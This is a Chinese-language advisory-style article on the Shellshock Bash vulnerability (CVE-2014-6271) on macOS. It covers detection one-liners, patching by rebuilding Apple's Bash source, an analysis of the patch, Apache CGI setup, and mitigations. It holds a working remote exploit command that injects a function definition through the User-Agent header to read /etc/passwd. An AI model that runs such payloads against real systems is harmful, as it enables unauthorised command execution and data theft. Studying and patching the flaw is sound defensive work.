---
title: macOS Shellshock Bash漏洞（CVE-2014-6271）本地编译修复指南及利用验证方法
description: 详细记录 macOS 系统受 Shellshock (CVE-2014-6271) 影响的验证方法、利用演示（本地环境变量注入与 CGI
  远程命令执行）、Apple 官方 Bash 源码编译打补丁全流程、补丁代码变更分析，以及 Apache CGI 模块在 macOS 上的启用配置步骤。
category: program-analysis
tags:
- Shellshock
- CVE-2014-6271
- Bash
- macOS
- 漏洞修复
- 源码编译
- CGI
- Apache
- 环境变量注入
- 360SRC
date: '2014-10-15'
updated: '2026-11-20'
---

## 漏洞概述

**Shellshock (CVE-2014-6271)** 是 GNU Bash 解析环境变量时因函数定义处理缺陷导致的任意代码执行漏洞。macOS 默认搭载的 Bash 版本（如 `GNU bash, version 3.2.51(1)-release (x86_64-apple-darwin13)`）受影响。虽然 macOS 默认未对外暴露高危服务，但若开发者启用了 Apache `mod_cgi` 并编写 CGI 脚本，即可形成远程攻击面，亦可用于内网渗透横向移动。

> 关联页面：[[0w1club-training-shellshock-cgi-exploitation]] 中系统讲解了 Shellshock 在 CGI 环境下的利用原理、User-Agent 头构造反弹 Shell 实战流程，并结合 Dirty COW (CVE-2016-5195) 提权完成完整攻击链复现。

## 影响版本与环境确认

```bash
$ bash --version
GNU bash, version 3.2.51(1)-release (x86_64-apple-darwin13)
```

macOS 默认 Apache 已加载 `cgi_module`，但 `httpd.conf` 中 CGI 功能默认关闭。若用户手动开启 CGI 并放置可执行脚本，则可触发远程代码执行。

## 漏洞验证方法

### 本地环境变量注入测试

```bash
env x='() { :;}; echo vulnerable' bash -c "echo this is a test"
```

- **存在漏洞** 输出：
  ```
  vulnerable
  this is a test
  ```
- **已修复** 输出：
  ```
  bash: warning: x: ignoring function definition attempt
  bash: error importing function definition for `x'
  this is a test
  ```

### 远程 CGI 利用演示

前提：目标 macOS 已配置 Apache CGI 并放置测试脚本 `poc.cgi`（见下文“Apache CGI 配置”）。

```bash
curl -A '() { foo;};echo;/bin/cat /etc/passwd' http://TargetIP/poc.cgi
```

成功利用将返回 `/etc/passwd` 内容，示例输出片段：

```
##
# User Database
#
nobody:*:-2:-2:Unprivileged User:/var/empty:/usr/bin/false
root:*:0:0:System Administrator:/var/root:/bin/sh
daemon:*:1:1:System Services:/var/root:/usr/bin/false
...
```

> 该利用方式与 [[0w1club-training-shellshock-cgi-exploitation]] 中通过 `User-Agent` 头注入 Bash 函数定义、配合 `() { :;}; command` 触发命令执行的原理一致。

## 官方源码编译修复全流程

Apple 未及时发布官方补丁时，可从 Apple 开源仓库获取 Bash 3.2 源码，应用 GNU 官方补丁 `bash32-052`（修复 CVE-2014-6271 及后续相关漏洞），使用 `xcodebuild` 编译替换系统 Bash。

### 获取源码与补丁

```bash
mkdir bash-fix && cd bash-fix
curl https://opensource.apple.com/tarballs/bash/bash-92.tar.gz | tar zxf -
cd bash-92/bash-3.2
curl https://ftp.gnu.org/pub/gnu/bash/bash-3.2-patches/bash32-052 | patch -p0
```

### 编译

```bash
cd ..
xcodebuild
```

编译产物位于 `build/Release/bash`（或 `build/Deployment/bash`），可直接替换 `/bin/bash` 与 `/bin/sh`（建议先备份原文件）。

### 修复后验证

```bash
env x='() { :;}; echo vulnerable' /path/to/new/bash -c "echo test"
# 应输出 warning 与 error，不再执行 injected command
```

## 补丁代码变更分析（bash32-052 核心改动）

补丁主要修改 `parse.y`、`builtins/evalstring.c`、`variables.c` 等文件，核心逻辑为：

1. **限制函数定义导入**：在 `initialize_shell_variables` / `parse_and_execute` 中增加标志位 `SEVAL_FUNCDEF` 与 `SEVAL_ONECMD`，禁止在非交互式、非源码读取场景下解析环境变量中的函数定义。
2. **严格校验函数名**：仅允许合法标识符作为函数名，拒绝包含特殊字符的变量名。
3. **清理恶意环境变量**：在 `import_function_list` 中若检测到非法函数定义，直接丢弃并报警 `ignoring function definition attempt`。

> 原文附带四张补丁 diff 截图（`2a1109e3...png`、`c5f3b9df...png`、`5a644a93...png`、`91ebe003...png`），展示了上述关键代码块的增删行。

## macOS Apache CGI 启用配置指南

若需在本地复现 CGI 攻击面，按以下步骤开启 Apache CGI 支持：

### 编辑主配置 `/etc/apache2/httpd.conf`

取消注释或添加：

```apache
AddHandler cgi-script .cgi
AddType text/html .shtml
AddOutputFilter INCLUDES .shtml
```

> 可扩展支持其他扩展名，如 `AddHandler cgi-script .cgi .pl`。

### 配置用户目录 CGI 执行权限 `/etc/apache2/users/username.conf`

```apache
<Directory "/Users/username/Sites/">
    Options Indexes FollowSymLinks MultiViews ExecCGI
    DirectoryIndex index.html index.cgi
    AllowOverride None
    Order allow,deny
    Allow from all
</Directory>
```

- `ExecCGI` 允许该目录下执行 CGI 脚本。
- `DirectoryIndex` 指定默认入口文件。

### 放置 CGI 脚本并赋予执行权限

```bash
cp poc.cgi /Users/username/Sites/
chmod +x /Users/username/Sites/poc.cgi
```

`poc.cgi` 示例（仅用于验证环境变量回显）：

```bash
#!/bin/bash
echo "Content-type:text/html"
echo ""
echo '<html><head><meta http-equiv="Content-Type" content="text/html;charset=UTF-8"><title>PoC</title></head><body><pre>'
/usr/bin/env
echo '</pre></body></html>'
```

### 重启 Apache

```bash
sudo apachectl restart
```

访问 `http://localhost/~username/poc.cgi` 即可看到环境变量列表；结合前述 `curl -A ...` 即可验证远程命令执行。

## 防护与缓解建议

1. **尽快编译安装打补丁后的 Bash**，或升级至 Apple 后续发布的安全更新版本（OS X 10.9.5 及更高版本已提供官方补丁）。
2. **最小化暴露面**：非必要不开启 Apache `mod_cgi`；生产环境 macOS 不应直接面向公网提供 CGI 服务。
3. **WAF / 入侵检测**：对 HTTP 请求头（`User-Agent`、`Referer`、`Cookie` 等）中的 `() {` 模式进行拦截告警。
4. **定期审计环境变量处理逻辑**：类似漏洞（CVE-2014-7169、CVE-2014-7186/7187 等）后续仍被发现，持续关注 GNU Bash 安全公告。

## 交叉引用

- [[0w1club-training-shellshock-cgi-exploitation]] — Shellshock CGI 利用原理、反弹 Shell 实战与 Dirty COW 提权完整攻击链
- 其他相关漏洞分析页面可通过标签 `Shellshock`、`CVE-2014-6271`、`Bash` 检索

## 参考资料

- GNU Bash 官方补丁发布页：<https://ftp.gnu.org/pub/gnu/bash/bash-3.2-patches/>
- Apple 开源仓库 Bash 源码：<https://opensource.apple.com/tarballs/bash/>
- 360 安全应急响应中心（360SRC）原文归档

## 来源

- [360安全应急响应中心-201408-202303_288](../sources/360安全应急响应中心-201408-202303_288.md)
